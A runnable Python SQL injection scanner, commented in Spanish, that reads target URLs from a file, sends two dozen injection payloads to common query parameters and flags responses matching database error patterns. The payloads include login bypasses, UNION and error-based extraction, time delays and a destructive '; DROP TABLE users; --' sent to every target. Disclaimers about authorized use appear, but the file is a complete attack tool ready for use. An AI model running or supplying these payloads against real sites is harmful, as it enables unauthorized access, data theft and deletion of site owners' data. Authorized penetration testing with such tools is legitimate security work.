#!/usr/bin/env python3
"""
SQL Injection Vulnerability Tester
==================================

Script para realizar pruebas automatizadas de SQL Injection en múltiples URLs.
Este script es únicamente para uso educativo y pruebas de seguridad autorizadas.

Autor: margandona
Fecha: Agosto 2025
"""

import requests
import sys
import time
from urllib.parse import urljoin, urlparse
from typing import List, Tuple, Optional
import re


class SQLInjectionTester:
    """Clase principal para realizar pruebas de SQL Injection"""
    
    def __init__(self, timeout: int = 10, delay: float = 1.0):
        """
        Inicializa el tester de SQL Injection
        
        Args:
            timeout (int): Tiempo de espera para las solicitudes HTTP
            delay (float): Retraso entre solicitudes para evitar sobrecargar el servidor
        """
        self.timeout = timeout
        self.delay = delay
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # Payloads comunes de SQL Injection
        self.sqli_payloads = [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "'; DROP TABLE users; --",
            "' UNION SELECT NULL--",
            "' AND (SELECT * FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
            "' OR 1=1#",
            "' OR 'a'='a",
            "'; WAITFOR DELAY '00:00:10' --",
            "' OR SLEEP(5) --",
            "1' AND 1=1 UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
            "' HAVING 1=1 --",
            "' GROUP BY columnnames HAVING 1=1 --",
            "' ORDER BY 1 --",
            "' OR 1=1 LIMIT 1 --",
            "') OR ('1'='1",
            "admin'--",
            "admin'/*",
            "' OR 1=1#",
            "' OR 1=1--",
            "' OR 1=1/*",
            "'||'1'='1",
            "' OR 'x'='x",
            "') OR ('x'='x"
        ]
        
        # Patrones de error típicos de bases de datos
        self.error_patterns = [
            r"syntax error",
            r"mysql_fetch",
            r"ORA-\d+",
            r"Microsoft OLE DB Provider for ODBC Drivers",
            r"Microsoft JET Database Engine",
            r"ODBC Microsoft Access Driver",
            r"SQLServer JDBC Driver",
            r"PostgreSQL query failed",
            r"Warning: mysql",
            r"valid MySQL result",
            r"MySqlClient\.",
            r"com\.mysql\.jdbc",
            r"Zend_Db_(Adapter|Statement)",
            r"supplied argument is not a valid MySQL",
            r"Column count doesn't match value count at row",
            r"mysql_num_rows\(\)",
            r"mysql_query\(\)",
            r"mysql_fetch_(array|assoc)",
            r"on MySQL result index",
            r"FrontPage Extensions",
            r"Microsoft Access Driver",
            r"JET Database Engine",
            r"Microsoft Access ODBC",
            r"Oracle error",
            r"Oracle driver",
            r"CLI Driver.*DB2",
            r"SQLite/JDBCDriver",
            r"SQLite.Exception",
            r"System.Data.SQLite.SQLiteException",
            r"Warning.*\Wmysqli?",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"PG::SyntaxError:",
            r"org\.postgresql\.util\.PSQLException",
            r"ERROR:\s\ssyntax error at or near",
            r"ERROR: parser: parse error at or near",
            r"PostgreSQL query failed: ERROR: parser:",
            r"function\.mysql",
            r"function\.mysqli",
            r"function\.pg",
            r"function\.oci"
        ]

    def load_targets(self, filename: str = "targets.txt") -> List[str]:
        """
        Carga las URLs objetivo desde un archivo
        
        Args:
            filename (str): Nombre del archivo que contiene las URLs
            
        Returns:
            List[str]: Lista de URLs válidas
        """
        targets = []
        try:
            with open(filename, 'r', encoding='utf-8') as file:
                for line_num, line in enumerate(file, 1):
                    url = line.strip()
                    if url and not url.startswith('#'):
                        # Validar formato básico de URL
                        if self._is_valid_url(url):
                            targets.append(url)
                        else:
                            print(f"[WARNING] Línea {line_num}: URL inválida ignorada: {url}")
                            
        except FileNotFoundError:
            print(f"[ERROR] Archivo {filename} no encontrado.")
            print(f"Crea un archivo llamado '{filename}' con las URLs a probar, una por línea.")
            return []
        except Exception as e:
            print(f"[ERROR] Error al leer el archivo {filename}: {e}")
            return []
            
        print(f"[INFO] Cargadas {len(targets)} URLs objetivo.")
        return targets

    def _is_valid_url(self, url: str) -> bool:
        """
        Valida si una URL tiene un formato básico correcto
        
        Args:
            url (str): URL a validar
            
        Returns:
            bool: True si la URL es válida
        """
        try:
            parsed = urlparse(url)
            return bool(parsed.netloc) and parsed.scheme in ['http', 'https']
        except:
            return False

    def _detect_sql_errors(self, content: str) -> List[str]:
        """
        Detecta errores de SQL en el contenido de la respuesta
        
        Args:
            content (str): Contenido de la respuesta HTTP
            
        Returns:
            List[str]: Lista de patrones de error encontrados
        """
        detected_errors = []
        content_lower = content.lower()
        
        for pattern in self.error_patterns:
            if re.search(pattern, content_lower, re.IGNORECASE):
                detected_errors.append(pattern)
                
        return detected_errors

    def test_url(self, base_url: str, parameter: str = "id") -> List[Tuple[str, str, List[str]]]:
        """
        Prueba una URL específica con múltiples payloads de SQL Injection
        
        Args:
            base_url (str): URL base a probar
            parameter (str): Parámetro a inyectar (por defecto "id")
            
        Returns:
            List[Tuple[str, str, List[str]]]: Lista de vulnerabilidades encontradas
        """
        vulnerabilities = []
        
        print(f"\n[INFO] Probando URL: {base_url}")
        print(f"[INFO] Parámetro objetivo: {parameter}")
        
        # Agregar separador si no existe
        separator = "&" if "?" in base_url else "?"
        
        for i, payload in enumerate(self.sqli_payloads, 1):
            try:
                # Construir URL con payload
                test_url = f"{base_url}{separator}{parameter}={payload}"
                
                print(f"[{i:2d}/{len(self.sqli_payloads)}] Probando payload: {payload[:50]}{'...' if len(payload) > 50 else ''}")
                
                # Realizar solicitud
                response = self.session.get(test_url, timeout=self.timeout)
                
                # Analizar respuesta
                detected_errors = self._detect_sql_errors(response.text)
                
                if detected_errors:
                    vulnerabilities.append((test_url, payload, detected_errors))
                    print(f"    [VULNERABLE] Errores detectados: {', '.join(detected_errors)}")
                
                # Retraso entre solicitudes
                time.sleep(self.delay)
                
            except requests.exceptions.Timeout:
                print(f"    [TIMEOUT] La solicitud excedió el tiempo límite ({self.timeout}s)")
            except requests.exceptions.ConnectionError:
                print(f"    [ERROR] Error de conexión")
            except requests.exceptions.RequestException as e:
                print(f"    [ERROR] Error en la solicitud: {e}")
            except Exception as e:
                print(f"    [ERROR] Error inesperado: {e}")
        
        return vulnerabilities

    def generate_report(self, all_vulnerabilities: List[Tuple[str, str, str, List[str]]]):
        """
        Genera un reporte de las vulnerabilidades encontradas
        
        Args:
            all_vulnerabilities: Lista de todas las vulnerabilidades encontradas
        """
        print("\n" + "="*80)
        print("REPORTE DE VULNERABILIDADES SQL INJECTION")
        print("="*80)
        
        if not all_vulnerabilities:
            print("[INFO] No se encontraron vulnerabilidades potenciales.")
            return
        
        print(f"[RESULTADO] Se encontraron {len(all_vulnerabilities)} vulnerabilidades potenciales:")
        
        for i, (base_url, vuln_url, payload, errors) in enumerate(all_vulnerabilities, 1):
            print(f"\n{i}. URL Base: {base_url}")
            print(f"   URL Vulnerable: {vuln_url}")
            print(f"   Payload: {payload}")
            print(f"   Errores detectados: {', '.join(errors)}")
        
        print("\n" + "="*80)
        print("IMPORTANTE: Estos resultados son indicativos y requieren verificación manual.")
        print("Usa esta información únicamente en sistemas que tengas autorización para probar.")
        print("="*80)

    def run_test_suite(self, targets_file: str = "targets.txt", parameters: List[str] = None):
        """
        Ejecuta la suite completa de pruebas
        
        Args:
            targets_file (str): Archivo con las URLs objetivo
            parameters (List[str]): Lista de parámetros a probar
        """
        if parameters is None:
            parameters = ["id", "user", "page", "cat", "item", "category", "product"]
        
        print("SQL INJECTION VULNERABILITY TESTER")
        print("="*50)
        print("ADVERTENCIA: Este script es solo para uso educativo y pruebas autorizadas.")
        print("="*50)
        
        # Cargar objetivos
        targets = self.load_targets(targets_file)
        if not targets:
            return
        
        all_vulnerabilities = []
        
        # Probar cada URL con cada parámetro
        for target_num, target in enumerate(targets, 1):
            print(f"\n[{target_num}/{len(targets)}] Procesando objetivo: {target}")
            
            for param in parameters:
                vulnerabilities = self.test_url(target, param)
                
                # Agregar al reporte global
                for vuln_url, payload, errors in vulnerabilities:
                    all_vulnerabilities.append((target, vuln_url, payload, errors))
        
        # Generar reporte final
        self.generate_report(all_vulnerabilities)


def main():
    """Función principal del script"""
    print("Iniciando SQL Injection Tester...")
    
    # Crear instancia del tester
    tester = SQLInjectionTester(timeout=10, delay=1.0)
    
    # Ejecutar pruebas
    tester.run_test_suite()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[INFO] Pruebas interrumpidas por el usuario.")
        sys.exit(0)
    except Exception as e:
        print(f"\n[ERROR] Error fatal: {e}")
        sys.exit(1)
